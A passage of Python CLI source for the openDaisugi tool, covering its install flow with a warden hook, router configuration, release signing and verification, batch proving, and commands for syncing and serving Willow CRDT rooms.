        selected_layers.add(Layer.BASE_URL)

    if ask and not enforce:
        typer.echo("Note: --ask only applies with --enforce; no operator ask will be wired.")
    # The message above is the contract: --ask without --enforce is a no-op.
    # effective_ask is what actually reaches every call site below: a plain
    # `ask` here would bake --ask (and the widened ~105s hook timeout) into an
    # audit-mode install while telling the operator it wasn't wired.
    effective_ask = ask and enforce

    if report is not None and report not in ("herdr", "coppice"):
        # Global Constraints §Exit codes: 1 = user error, not 2 (warden deny)
        # — a bad --report value never touched the warden. STE100 (whole-branch
        # review, minor 10): teach the next command instead of echoing the
        # bad value back.
        typer.echo(
            "Error: --report must be herdr or coppice. Run: daisugi install --report herdr",
            err=True,
        )
        raise typer.Exit(code=1)
    effective_report = report

    # Check the routing mode before anything is written, so a bad value
    # leaves the harness and config.yaml as they were.
    routing_update = _plan_routing_update(
        home,
        routing_mode,
        router=router or Layer.BASE_URL in selected_layers,
        efficient_model=efficient_model,
        capable_model=capable_model,
        api_key_env=api_key_env,
    )

    if runtimes and Layer.WARDEN in selected_layers:
        # A relative warden root is refused before the plan prints and before
        # any write, in a dry run too.
        from opendaisugi.install import WardenRootError, _absolute_warden_root
        from opendaisugi.warden import DEFAULT_WARDEN_ROOT

        try:
            _absolute_warden_root(DEFAULT_WARDEN_ROOT)
        except WardenRootError as exc:
            typer.echo(f"daisugi install: {exc}. Nothing was changed.", err=True)
            raise typer.Exit(code=2)

    typer.echo("\nDetected runtimes:")
    for rt in runtimes:
        typer.echo(f"  ✓ {rt.name}")

    plans = {
        rt.name: rt.plan(
            home,
            selected_layers,
            enforce=enforce,
            ask=effective_ask,
            base_url=base_url,
            report=effective_report,
        )
        for rt in runtimes
    }

    typer.echo("\nopenDaisugi will make these changes:\n")
    unit_shown = False
    for rt in runtimes:
        typer.echo(f"[{rt.name}]")
        for step in plans[rt.name]:
            if step.layer is Layer.PANDO and str(step.target).endswith(PANDO_UNIT_NAME):
                if unit_shown:
                    continue  # Claude Code and Hermes share the one unit
                unit_shown = True
            target_hint = f"  → {step.target}" if step.target else ""
            marker = "+" if step.supported else "!"
            typer.echo(f"  {marker} [{step.layer.value}] {step.description}{target_hint}")
        typer.echo("")

    gap_lines = [
        f"  [{rt.name}] {step.layer.value}: {step.description}"
        for rt in runtimes
        for step in plans[rt.name]
        if not step.supported
    ]
    if gap_lines:
        typer.echo("Honest gaps (selected but not wired for this harness):")
        for line in gap_lines:
            typer.echo(line)
        typer.echo("")

    typer.echo("Skill is discovered on demand — zero added tokens for simple sessions.")
    if Layer.CAPTURE in selected_layers:
        captures = _tilde(data_home(home=home) / "captures")
        typer.echo(f"Tool calls are captured to {captures}/ for distillation.\n")
    else:
        typer.echo("")

    # The warden hook and the default policy are written here; the envelope it
    # checks against is not. With
    # no envelope registered, enforce mode denies every call.
    # Said only when a hook is written: on a harness with no warden, the gap
    # list above already says so.
    if Layer.WARDEN in selected_layers and any(
        step.layer is Layer.WARDEN and step.supported for plan in plans.values() for step in plan
    ):
        typer.echo(
            "The warden checks each call against a registered envelope — this install "
            "writes the hook and the warden's default policy, not the envelope. Run "
            "`daisugi warden init` to register one "
            "(add --allow-shell-decomposition to admit `a && b` and pipes).\n"
        )

    if routing_update is not None:
        typer.echo(f"Router: set routing_mode to {routing_update['routing_mode']}.")

    if dry_run:
        typer.echo("Dry run — no files written.")
        return

    if not yes:
        confirmed = typer.confirm("Proceed?", default=False)
        if not confirmed:
            typer.echo("Aborted.")
            raise typer.Exit(code=0)

    unit_lines, prev_hook = _arm_pando_unit_hook(home)
    try:
        result = _install(
            home=home,
            yes=True,
            runtimes=runtimes,
            layers=selected_layers,
            enforce=enforce,
            ask=effective_ask,
            base_url=base_url,
            report=effective_report,
        )
    finally:
        _disarm_pando_unit_hook(prev_hook)
    _say_unit_lines(unit_lines)

    if result.modified_files:
        typer.echo("\nDone. Files modified:")
        for f in result.modified_files:
            typer.echo(f"  {f}")
        for note in result.notes:
            typer.echo(note)
        typer.echo(f"\n{RESTART_LINE}")
    elif not result.failures:
        from opendaisugi.install import LEFT_AS_IS

        # A hook install left as it is was not configured by this run.
        if not any(LEFT_AS_IS in note for note in result.notes):
            typer.echo("\nAll runtimes were already configured — nothing changed.")
        else:
            typer.echo("")
        for note in result.notes:
            typer.echo(note)
    # A runtime whose apply raised wrote nothing. Say which, and exit 1 at
    # the end: never report it as already configured.
    for failure in result.failures:
        typer.echo(f"Failed: {failure}. Nothing was written for it.", err=True)

    # Persist the compound-shell default. This is the only channel that reaches
    # `hook auto-tend`, which runs from cron and from a detached spawn — no argv
    # to carry a flag, stdout and stderr on DEVNULL.
    if allow_shell_decomposition is not None:
        from opendaisugi.config import load_config, save_config

        cfg_path = data_home(home=home) / "config.yaml"
        save_config(
            load_config(cfg_path).model_copy(
                update={"shell_allow_decomposition": allow_shell_decomposition}
            ),
            cfg_path,
        )
        state = "on" if allow_shell_decomposition else "off"
        typer.echo(
            f"Compound-shell decomposition default: {state} ({cfg_path}) — config is "
            "your data, so it survives --uninstall; edit or delete the file to reset it."
        )
        _warn_if_decomposition_unusable(allow_shell_decomposition)

    if routing_update is not None:
        _apply_routing_update(home, routing_update)

    if effective_report is not None:
        # Every --report value is persisted, herdr included (Fix round 1,
        # Finding 2) — otherwise the field can go stale relative to what's
        # actually installed (e.g. a later --report herdr leaving a prior
        # run's "coppice" sitting in config.yaml).
        from opendaisugi.config import load_config, save_config

        cfg_path = data_home(home=home) / "config.yaml"
        save_config(
            load_config(cfg_path).model_copy(update={"floor_report": effective_report}), cfg_path
        )
        if effective_report == "coppice":
            typer.echo(
                f"Floor report set to coppice. Saved in {cfg_path}. "
                "The coppice server is built. Nothing reports to it yet."
            )

    # Ask once whether to distil repeated tasks in the background (Phase A).
    # Interactive only; a --yes install leaves consent unasked (opt-in, never
    # assumed). Distillation affects only cost — the guard enforces safety.
    if not yes:
        from opendaisugi.config import ensure_auto_tend_consent, load_config

        cfg_path = data_home(home=home) / "config.yaml"
        if load_config(cfg_path).auto_tend is None:
            after = ensure_auto_tend_consent(
                load_config(cfg_path),
                lambda: typer.confirm(
                    "\nLet openDaisugi distil your repeated tasks in the background, "
                    "so reuse compounds automatically? (only affects cost — the "
                    "guard enforces safety either way)",
                    default=True,
                ),
                path=cfg_path,
            )
            if after.auto_tend:
                typer.echo(
                    "Background distillation is ON — no cron needed: your capture "
                    "hook kicks off a rate-limited tend on its own. (You can also "
                    "run `daisugi hook auto-tend` any time.)"
                )
            else:
                typer.echo("Left OFF — run `daisugi tend` yourself whenever you want it.")

    from opendaisugi.install import temporary_exe_note, unrunnable_commands

    broken = unrunnable_commands(
        [rt for rt in runtimes if not any(f.startswith(f"{rt.name}:") for f in result.failures)],
        home=home,
    )
    for line in broken:
        typer.echo(line, err=True)
    temporary = temporary_exe_note()
    if temporary:
        typer.echo(temporary, err=True)
    if result.failures or broken:
        raise typer.Exit(code=1)


def _arm_pando_unit_hook(home: Path) -> "tuple[list[tuple[bool, str]], object]":
    """Set the hook that runs systemctl for the pando follow service, and
    return where its lines go. The real systemctl runs only for the real home
    of the user who runs it (never for a scratch HOME, so a test or a compare
    run cannot touch the owner's services) and only with DAISUGI_NO_SYSTEMCTL
    unset. A failure is one line and goes on: the files are written either
    way."""
    import pwd
    import shutil as _shutil
    import subprocess

    from opendaisugi import install as _inst

    lines: list[tuple[bool, str]] = []
    prev = _inst.UNIT_HOOK
    if prev is not None or os.environ.get("DAISUGI_NO_SYSTEMCTL"):
        return lines, prev
    try:
        real = os.path.normpath(pwd.getpwuid(os.getuid()).pw_dir) == os.path.normpath(str(home))
    except KeyError:
        real = False
    systemctl = _shutil.which("systemctl")
    if not real or systemctl is None:
        return lines, prev

    def run(*args: str) -> None:
        r = subprocess.run(
            [systemctl, "--user", *args], capture_output=True, text=True, timeout=20, check=False
        )
        if r.returncode != 0:
            first = (r.stderr or "").strip().splitlines()[:1]
            raise RuntimeError(f"systemctl --user {args[0]}: exit {r.returncode}: {''.join(first)}")

    def hook(action: str, unit: str) -> None:
        by_hand = {"enable": "enable --now", "disable": "disable --now"}.get(
            action, "daemon-reload"
        )
        try:
            if action == "enable":
                run("daemon-reload")
                run("enable", "--now", unit)
                lines.append((False, f"Pando follow service is enabled and running ({unit})."))
            elif action == "disable":
                run("disable", "--now", unit)
            else:
                run("daemon-reload")
        except Exception as exc:  # noqa: BLE001 - one line, then go on
            lines.append(
                (
                    True,
                    f"Pando follow service: {exc}. Do it yourself: systemctl --user {by_hand} {unit}",
                )
            )

    _inst.UNIT_HOOK = hook
    return lines, prev


def _disarm_pando_unit_hook(prev: object) -> None:
    from opendaisugi import install as _inst

    _inst.UNIT_HOOK = prev  # type: ignore[assignment]


def _say_unit_lines(lines: "list[tuple[bool, str]]") -> None:
    for is_err, line in lines:
        typer.echo(line, err=is_err)


def _plan_routing_update(
    home: Path,
    routing_mode: str | None,
    *,
    router: bool,
    efficient_model: str | None,
    capable_model: str | None,
    api_key_env: str | None = None,
) -> dict | None:
    """The config.yaml fields a --routing-mode choice sets, checked, or None for no change.

    Every refusal exits with code 1 before anything is written.
    """
    if routing_mode is None:
        if efficient_model or capable_model or api_key_env is not None:
            typer.echo(
                "Note: --efficient-model, --capable-model and --api-key-env apply with "
                "--routing-mode switchyard."
            )
        return None
    if routing_mode not in _ROUTING_MODES:
        _fail(
            f"unknown --routing-mode {routing_mode!r}.",
            "the router knows four choosers.",
            f"choose one of: {', '.join(_ROUTING_MODES)}",
            code=1,
        )
    if not router:
        typer.echo(
            "Note: --routing-mode only applies with --router. This run writes no router config."
        )
        return None
    update: dict = {"routing_mode": routing_mode}
    if routing_mode != "switchyard":
        return update
    from opendaisugi.config import load_config
    from opendaisugi.routing_switchyard import render_switchyard_toml, targets_from_config

    cfg = load_config(data_home(home=home) / "config.yaml")
    efficient = efficient_model or cfg.switchyard_efficient_model
    if not efficient:
        _fail(
            "--routing-mode switchyard needs an efficient model.",
            "the stage router chooses between a capable tier and a cheaper one.",
            "add --efficient-model <id>: a local model id, or a claude-* id.",
            code=1,
        )
    update["switchyard_efficient_model"] = efficient
    update["switchyard_capable_model"] = capable_model or cfg.switchyard_capable_model
    if api_key_env is not None:
        update["switchyard_api_key_env"] = api_key_env.strip() or None
    candidate = cfg.model_copy(update=update)
    try:
        # The key variable is checked when the router starts, in its own
        # environment, not in the shell that runs install.
        render_switchyard_toml(
            targets_from_config(candidate),
            route_id=cfg.switchyard_route_id,
            api_key_present=lambda name: True,
        )
    except ValueError as exc:
        _fail(
            f"cannot build the Switchyard route: {exc}",
            "the two tiers must name two different models.",
            "run again with a different --efficient-model or --capable-model.",
            code=1,
        )
    return update


def _apply_routing_update(home: Path, update: dict) -> None:
    """Save the router fields, and for switchyard write the TOML file next to them."""
    from opendaisugi.config import load_config, save_config

    cfg_path = data_home(home=home) / "config.yaml"
    cfg = load_config(cfg_path).model_copy(update=update)
    save_config(cfg, cfg_path)
    if cfg.routing_mode != "switchyard":
        typer.echo(
            f"Routing mode set to {cfg.routing_mode} in {cfg_path}. "
            "Restart `daisugi router serve` to use it."
        )
        return
    from opendaisugi.routing_switchyard import (
        INSTALL_CMD,
        client_auth_modes,
        locate_binary,
        render_switchyard_toml,
        targets_from_config,
        write_switchyard_config,
    )

    targets = targets_from_config(cfg)
    toml_path = write_switchyard_config(
        data_home(home=home),
        render_switchyard_toml(
            targets, route_id=cfg.switchyard_route_id, api_key_present=lambda name: True
        ),
    )
    auth = client_auth_modes(targets)
    typer.echo(f"Switchyard routing mode: wrote {toml_path} and set routing_mode in {cfg_path}.")
    typer.echo(f"  capable tier {targets.capable_id}: {auth['capable']}")
    typer.echo(f"  efficient tier {targets.efficient_id}: {auth['efficient']}")
    if targets.api_key_env and not os.environ.get(targets.api_key_env):
        typer.echo(
            f"  {targets.api_key_env} is not set in this shell. The router refuses to start "
            "until it is set in the shell that starts it."
        )
    if locate_binary() is None:
        typer.echo(f"  switchyard-server is not on PATH yet. Install it with: {INSTALL_CMD}")
    typer.echo("  Start it with: daisugi router serve --routing-mode switchyard")


@release_app.command("keygen")
def release_keygen_cmd(
    out_dir: Path = typer.Option(
        Path.cwd(), "--out-dir", help="Directory to write the keypair into."
    ),
    name: str = typer.Option("release_signing", "--name", help="Key file basename."),
) -> None:
    """Generate an ed25519 release-signing keypair.

    Writes ``<name>.key`` (private, chmod 600) and ``<name>.pub`` (public). Keep
    the private half OFFLINE — this command never uploads or registers anything.
    Publish the ``.pub`` and have downloaders add it to their trusted-signer
    registry (``daisugi`` uses ``~/.opendaisugi/trusted_signers.json``).
    """
    from opendaisugi.signing import generate_keypair

    out_dir.mkdir(parents=True, exist_ok=True)
    priv_b64, pub_b64 = generate_keypair()
    priv_path = out_dir / f"{name}.key"
    pub_path = out_dir / f"{name}.pub"
    priv_path.write_text(priv_b64 + "\n", encoding="utf-8")
    priv_path.chmod(0o600)
    pub_path.write_text(pub_b64 + "\n", encoding="utf-8")
    typer.echo(f"private key → {priv_path} (chmod 600 — keep it offline)")
    typer.echo(f"public key  → {pub_path}")
    typer.echo(f"public key (b64): {pub_b64}")


@release_app.command("sign")
def release_sign_cmd(
    artifacts: list[Path] = typer.Argument(..., help="Release artifact files to sign."),
    version: str = typer.Option(..., "--version", help="Release version string."),
    key: Path = typer.Option(..., "--key", help="Path to the base64 ed25519 private key."),
    signer: str = typer.Option(..., "--signer", help="Signer name to bind into the manifest."),
    out: Path = typer.Option(Path("release-manifest.json"), "--out", "-o"),
) -> None:
    """Build a SHA-256 manifest over ARTIFACTS and sign it."""
    from datetime import datetime, timezone

    from opendaisugi.release import build_manifest, dump_manifest, sign_manifest

    missing = [str(a) for a in artifacts if not a.exists()]
    if missing:
        typer.echo(f"no such artifact(s): {', '.join(missing)}", err=True)
        raise typer.Exit(code=2)
    from opendaisugi.release import duplicate_names

    dup = duplicate_names(artifacts)
    if dup:
        typer.echo(
            f"two artifacts share a name: {', '.join(dup)} "
            f"(the manifest names each artifact by its file name)",
            err=True,
        )
        raise typer.Exit(code=2)
    created_at = datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")
    manifest = build_manifest(list(artifacts), version=version, created_at=created_at)
    priv = key.read_text(encoding="utf-8").strip()
    signed = sign_manifest(manifest, priv, signer=signer)
    dump_manifest(signed, out)
    typer.echo(f"signed manifest ({len(signed['artifacts'])} artifacts) → {out}")


@release_app.command("verify")
def release_verify_cmd(
    manifest_path: Path = typer.Argument(..., help="Path to the signed release manifest."),
    artifact_dir: Path = typer.Option(
        Path.cwd(), "--artifact-dir", help="Directory holding the artifacts to check."
    ),
    signer: list[str] = typer.Option(
        None,
        "--signer",
        help="Trusted signer name(s) to accept. Repeatable. "
        "Default: every signer in the local registry.",
    ),
    registry_path: Path = typer.Option(
        None,
        "--registry",
        help="Trusted-signer registry JSON (default: trusted_signers.json in the data directory).",
    ),
) -> None:
    """Verify a release: trusted signature AND intact artifacts. Fails closed."""
    from opendaisugi.release import load_manifest, verify_release
    from opendaisugi.signing import TrustedSignerRegistry, default_registry_path

    reg = TrustedSignerRegistry.load(registry_path or default_registry_path())
    signer_names = signer or reg.names()
    if not signer_names:
        typer.echo(
            f"no trusted signers: add the release pubkey to {reg.path} or pass --signer",
            err=True,
        )
        raise typer.Exit(code=1)

    manifest = load_manifest(manifest_path)
    result = verify_release(
        manifest,
        artifact_dir=artifact_dir,
        registry=reg,
        signer_names=signer_names,
    )
    if result.ok:
        typer.echo(f"OK — {result.reason} (signer: {result.signer})")
        raise typer.Exit(code=0)
    typer.echo(f"FAILED — {result.reason}", err=True)
    raise typer.Exit(code=1)


@batch_app.command("prove")
def batch_prove_cmd(
    declaration: Path = typer.Argument(..., help="Path to a BatchDeclaration JSON."),
    envelope: Path = typer.Option(
        ..., "--envelope", "-e", help="Envelope JSON to prove the footprint against."
    ),
) -> None:
    """Statically prove a declared batch before any iteration.

    Resolves every item to its concrete write-set, proves each write is inside both
    the envelope and the declared footprint F using the same concrete matcher the
    runtime warden uses, and probes reversibility. Exits non-zero (fail-closed) if the
    program is non-batchable, any write is unprovable or under-declared, or any target
    would be irreversible.
    """
    from opendaisugi.batch import (
        BatchDeclaration,
        classify_declaration,
        prove_footprint,
        would_be_reversible,
    )
    from opendaisugi.models import Envelope

    decl = BatchDeclaration.model_validate_json(declaration.read_text())
    env = Envelope.model_validate_json(envelope.read_text())

    cls = classify_declaration(decl)
    if not cls.batchable:
        kinds = ", ".join(sorted({nb["type"] for nb in cls.non_batchable}))
        typer.echo(
            f"NOT BATCHABLE — program contains non-batchable step kind(s): {kinds}", err=True
        )
        raise typer.Exit(code=1)

    proof = prove_footprint(decl, env)
    for w in proof.resolved_writes:
        typer.echo(f"  write: {w}")
    irreversible = [w for w in proof.resolved_writes if not would_be_reversible(w)]

    if proof.ok and not irreversible:
        typer.echo(
            f"PROVABLE — {len(proof.resolved_writes)} write(s), all inside the "
            "envelope and the declared footprint F; one proof covers all N."
        )
        raise typer.Exit(code=0)
    if not proof.ok:
        typer.echo(f"UNPROVABLE — {proof.reason}", err=True)
    if irreversible:
        typer.echo(f"IRREVERSIBLE TARGETS (cannot enter a batch): {irreversible}", err=True)
    raise typer.Exit(code=1)


def _echo_room_error(exc: Exception, *, json_output: bool = False) -> None:
    from opendaisugi.room import RoomError

    if isinstance(exc, RoomError):
        if json_output:
            typer.echo(json.dumps(exc.to_error_dict(), ensure_ascii=False), err=True)
            return
        typer.echo(f"error: {exc}", err=True)
        if exc.hint:
            typer.echo(f"hint: {exc.hint}", err=True)
        return
    if json_output:
        typer.echo(json.dumps({"ok": False, "error": str(exc)}, ensure_ascii=False), err=True)
        return
    typer.echo(f"error: {exc}", err=True)


@willow_app.command("init")
def room_init_cmd(
    name: str = typer.Argument(..., help="Room name (alphanumeric, '.', '_', '-')."),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Create a local Willow CRDT room directory (idempotent)."""
    from opendaisugi.room import (
        PANDO_MISSING_NOTICE,
        RoomError,
        detect_pando_status,
        init_room,
        load_room,
    )

    try:
        rdir = init_room(name, root=root)
        room = load_room(rdir)
    except RoomError as exc:
        _echo_room_error(exc, json_output=json_output)
        raise typer.Exit(code=2) from exc

    pando = detect_pando_status()
    if not pando["pando_detected"]:
        typer.echo(PANDO_MISSING_NOTICE, err=True)

    info = {
        "room_id": room.room_id,
        "path": str(rdir),
        "digest": room.digest(),
        "events": len(room.delivered),
        "summaries": len(room.summaries),
        "heads": room.heads(),
        "pando_detected": pando["pando_detected"],
        "pando_stores": pando["pando_stores"],
    }
    if json_output:
        typer.echo(json.dumps(info, ensure_ascii=False))
        return
    typer.echo(f"room: {room.room_id}")
    typer.echo(f"path: {rdir}")
    typer.echo(f"digest: {info['digest']}")


@willow_app.command("post")
def room_post_cmd(
    name: str = typer.Argument(..., help="Room name."),
    text: str = typer.Argument(
        ..., help="Message text to append (may end with <summary>...</summary>)."
    ),
    author: str = typer.Option(..., "--author", help="Author identifier (human or bot id)."),
    summary: str | None = typer.Option(
        None,
        "--summary",
        help="One-line summary (1-240 chars). Auto-derived for human posts if omitted; required for bot_reply and system posts (or inline via <summary>...</summary>).",
    ),
    kind: str = typer.Option(
        "human",
        "--kind",
        help="Event kind: human | bot_reply | system | lease.",
    ),
    reply_to: str | None = typer.Option(
        None, "--reply-to", help="Parent event_id this message replies to (checked in before(u))."
    ),
    model: str | None = typer.Option(
        None, "--model", help="Optional model identifier for bot replies."
    ),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Append an immutable content-addressed event to a Willow room."""
    from opendaisugi.room import RoomError, post_event, room_dir

    try:
        rdir = room_dir(name, root=root)
        ev = post_event(
            rdir,
            author=author,
            text=text,
            summary=summary,
            kind=kind,
            reply_to=reply_to,
            model=model,
        )
    except RoomError as exc:
        _echo_room_error(exc, json_output=json_output)
        raise typer.Exit(code=2) from exc

    if json_output:
        typer.echo(json.dumps(ev.to_dict(), ensure_ascii=False))
        return
    typer.echo(f"{ev.event_id}  {ev.author}  {ev.kind}")


@willow_app.command("sync")
def room_sync_cmd(
    name: str = typer.Argument(..., help="Room name."),
    git_remote: str | None = typer.Option(
        None, "--git", help="Sync via a Git remote URL or bare repo path."
    ),
    ssh_target: str | None = typer.Option(
        None, "--ssh", help="Sync via SSH rsync target ([user@]host:/remote/path)."
    ),
    dir_path: Path | None = typer.Option(
        None, "--dir", help="Sync via a shared local or mounted directory."
    ),
    http_url: str | None = typer.Option(
        None, "--http", help="Sync via a self-hosted `daisugi willow serve` HTTP URL."
    ),
    branch: str = typer.Option("main", "--branch", help="Git branch name for --git sync."),
    auth_token: str | None = typer.Option(
        None, "--auth-token", "--token", help="Optional Bearer auth secret for --http sync."
    ),
    save: bool = typer.Option(
        True,
        "--save/--no-save",
        help="Save the explicit transport as this room's default remote in room.json.",
    ),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Sync a Willow room over Git, SSH, a shared directory, or HTTP."""
    from opendaisugi.room import (
        RoomError,
        read_room_remote,
        room_dir,
        save_room_remote,
        sync_dir,
        sync_git,
        sync_http,
        sync_ssh,
        sync_with_remote,
    )

    chosen = sum(x is not None for x in (git_remote, ssh_target, dir_path, http_url))
    if chosen > 1:
        typer.echo(
            "error: pass at most one transport: --git, --ssh, --dir, or --http",
            err=True,
        )
        raise typer.Exit(code=2)

    try:
        rdir = room_dir(name, root=root)
        if chosen == 0:
            saved = read_room_remote(rdir)
            if saved is None:
                typer.echo(
                    "error: no saved remote in room.json; pass one of --git, --ssh, --dir, or --http",
                    err=True,
                )
                raise typer.Exit(code=2)
            if auth_token is not None and saved.get("transport") == "http":
                saved = dict(saved, auth_token=auth_token)
            res = sync_with_remote(rdir, saved)
        elif git_remote is not None:
            res = sync_git(rdir, git_remote, branch=branch)
            if save:
                save_room_remote(rdir, "git", git_remote, branch=branch)
        elif ssh_target is not None:
            res = sync_ssh(rdir, ssh_target)
            if save:
                save_room_remote(rdir, "ssh", ssh_target)
        elif dir_path is not None:
            res = sync_dir(rdir, dir_path)
            if save:
                save_room_remote(rdir, "dir", str(dir_path))
        else:
            assert http_url is not None
            res = sync_http(rdir, http_url, token=auth_token)
            if save:
                save_room_remote(rdir, "http", http_url, auth_token=auth_token)
    except RoomError as exc:
        _echo_room_error(exc, json_output=json_output)
        raise typer.Exit(code=1) from exc

    if json_output:
        typer.echo(json.dumps(res.to_dict(), ensure_ascii=False))
        return
    typer.echo(
        f"room: {res.room_id} ({res.transport}) "
        f"pulled={res.pulled_events}e/{res.pulled_summaries}s "
        f"pushed={res.pushed_events}e/{res.pushed_summaries}s "
        f"rejected={res.rejected_events}e/{res.rejected_summaries}s "
        f"digest={res.digest[:16]}"
    )


@willow_app.command("view")
def room_view_cmd(
    name: str = typer.Argument(..., help="Room name."),
    fmt: str = typer.Option("md", "--format", help="Output format: md | json."),
    max_bytes: int = typer.Option(
        32_768, "--max-bytes", help="Strict UTF-8 byte ceiling for rendered view."
    ),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Alias for --format json."),
) -> None:
    """Render a bounded room view (default <= 32 KiB) for humans or models."""
    from opendaisugi.room import RoomError, canonical_json, load_room, room_dir

    selected = "json" if json_output else fmt
    if selected not in ("md", "json"):
        typer.echo(f"error: --format must be 'md' or 'json', got {selected!r}", err=True)
        raise typer.Exit(code=2)

    try:
        room = load_room(room_dir(name, root=root))
        if selected == "json":
            typer.echo(canonical_json(room.render_view(max_bytes=max_bytes)), nl=False)
        else:
            typer.echo(room.render_markdown(max_bytes=max_bytes), nl=False)
    except RoomError as exc:
        _echo_room_error(exc, json_output=selected == "json")
        raise typer.Exit(code=2) from exc


@willow_app.command("show")
def room_show_cmd(
    name: str = typer.Argument(..., help="Room name."),
    event_id: str = typer.Argument(..., help="Full 24-hex event_id or unambiguous hex prefix."),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Print complete event JSON record."),
) -> None:
    """Print the complete verbatim text (or full JSON) of any room event/blob."""
    from opendaisugi.room import RoomError, canonical_json, load_room, room_dir

    try:
        room = load_room(room_dir(name, root=root))
        ev = room.get_event(event_id)
    except RoomError as exc:
        _echo_room_error(exc, json_output=json_output)
        raise typer.Exit(code=2) from exc

    if json_output:
        typer.echo(canonical_json(ev.to_dict()))
        return
    text = str(ev.payload.get("text", ""))
    typer.echo(text, nl=not text.endswith("\n"))


@willow_app.command("status")
def room_status_cmd(
    name: str = typer.Argument(..., help="Room name."),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show Willow room digest, heads, event counts, and rejections."""
    from opendaisugi.room import (
        PANDO_MISSING_NOTICE,
        RoomError,
        detect_pando_status,
        hide_url_secrets,
        load_room,
        read_room_remote,
        room_dir,
    )

    try:
        rdir = room_dir(name, root=root)
        room = load_room(rdir)
    except RoomError as exc:
        _echo_room_error(exc, json_output=json_output)
        raise typer.Exit(code=2) from exc
    # A refused remote is no reason to keep the room shut.
    saved_remote, remote_error = None, None
    try:
        saved_remote = read_room_remote(rdir)
    except RoomError as exc:
        remote_error = str(exc)

    pando = detect_pando_status()
    if not pando["pando_detected"]:
        typer.echo(PANDO_MISSING_NOTICE, err=True)

    info: dict[str, Any] = {
        "room_id": room.room_id,
        "path": str(rdir),
        "digest": room.digest(),
        "events": len(room.delivered),
        "summaries": len(room.summaries),
        "heads": room.heads(),
        "quarantined": len(room.quarantine),
        "rejected": len(room.rejected) + len(room.rejected_summaries),
        "pando_detected": pando["pando_detected"],
        "pando_stores": pando["pando_stores"],
    }
    if saved_remote is not None:
        safe_remote = {k: v for k, v in saved_remote.items() if k != "auth_token"}
        safe_remote["target"] = hide_url_secrets(safe_remote["target"])
        if "auth_token" in saved_remote:
            safe_remote["auth_token_configured"] = True
        info["remote"] = safe_remote
    if remote_error is not None:
        info["remote_error"] = remote_error

    if json_output:
        typer.echo(json.dumps(info, ensure_ascii=False))
        return
    typer.echo(f"room: {info['room_id']}")
    typer.echo(f"path: {info['path']}")
    typer.echo(f"digest: {info['digest']}")
    typer.echo(f"events: {info['events']}")
    typer.echo(f"summaries: {info['summaries']}")
    typer.echo(f"heads: {', '.join(info['heads']) if info['heads'] else '(none)'}")
    typer.echo(f"quarantined: {info['quarantined']}")
    typer.echo(f"rejected: {info['rejected']}")
    if saved_remote is not None:
        typer.echo(f"remote: {safe_remote['transport']} {safe_remote['target']}")
    if remote_error is not None:
        typer.echo(f"remote: {remote_error}")


@willow_app.command("log")
def room_log_cmd(
    name: str = typer.Argument(..., help="Room name."),
    limit: int = typer.Option(20, "--limit", help="Show the newest N causal events (0 for all)."),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Print room events in deterministic causal order."""
    from opendaisugi.room import BLOB_INLINE_THRESHOLD_BYTES, RoomError, load_room, room_dir

    if limit < 0:
        typer.echo("error: --limit must be >= 0", err=True)
        raise typer.Exit(code=2)
    try:
        room = load_room(room_dir(name, root=root))
    except RoomError as exc:
        _echo_room_error(exc, json_output=json_output)
        raise typer.Exit(code=2) from exc

    events = room.ordered_events()
    if limit > 0:
        events = events[-limit:]
    if json_output:
        typer.echo(json.dumps([ev.to_dict() for ev in events], ensure_ascii=False))
        return
    for ev in events:
        raw_text = str(ev.payload.get("text", ""))
        summary = str(ev.payload.get("summary", "")).strip()
        text_bytes = len(raw_text.encode("utf-8"))
        if text_bytes > BLOB_INLINE_THRESHOLD_BYTES and summary:
            display = f"{summary} [blob: {text_bytes} bytes]"
        else:
            display = " ".join(raw_text.splitlines()) or summary
        extra = ""
        if ev.payload.get("model"):
            extra += f" model={ev.payload['model']}"
        if ev.payload.get("reply_to"):
            extra += f" reply_to={str(ev.payload['reply_to'])[:8]}"
        typer.echo(f"{ev.event_id[:8]}  {ev.author}  {ev.kind}{extra}  {display}")


@willow_app.command("serve")
def room_serve_cmd(
    name: str = typer.Argument(..., help="Room name."),
    bind: str = typer.Option(
        "127.0.0.1:8097", "--bind", help="Bind address as host:port (default 127.0.0.1:8097)."
    ),
    auth_token: str | None = typer.Option(
        None,
        "--auth-token",
        "--token",
        help="Optional Bearer auth secret required on /manifest, /sync, /status, /view, and /events.",
    ),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
) -> None:
    """Run a zero-dependency in-memory persistent HTTP JSON relay for one Willow room."""
    import signal

    from opendaisugi.room import RoomError, make_room_server, room_dir

    try:
        rdir = room_dir(name, root=root)
        server = make_room_server(rdir, bind=bind, token=auth_token)
    except (RoomError, OSError) as exc:
        _echo_room_error(exc)
        raise typer.Exit(code=2) from exc

    host, port = server.server_address[:2]
    typer.echo(f"serving room {server.room_id} on http://{host}:{port}")
    sys.stdout.flush()

    def _stop(_signum: int, _frame: Any) -> None:
        raise KeyboardInterrupt

    prev_term = signal.signal(signal.SIGTERM, _stop)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        signal.signal(signal.SIGTERM, prev_term)
        server.server_close()


@willow_app.command("invite")
def room_invite_cmd(
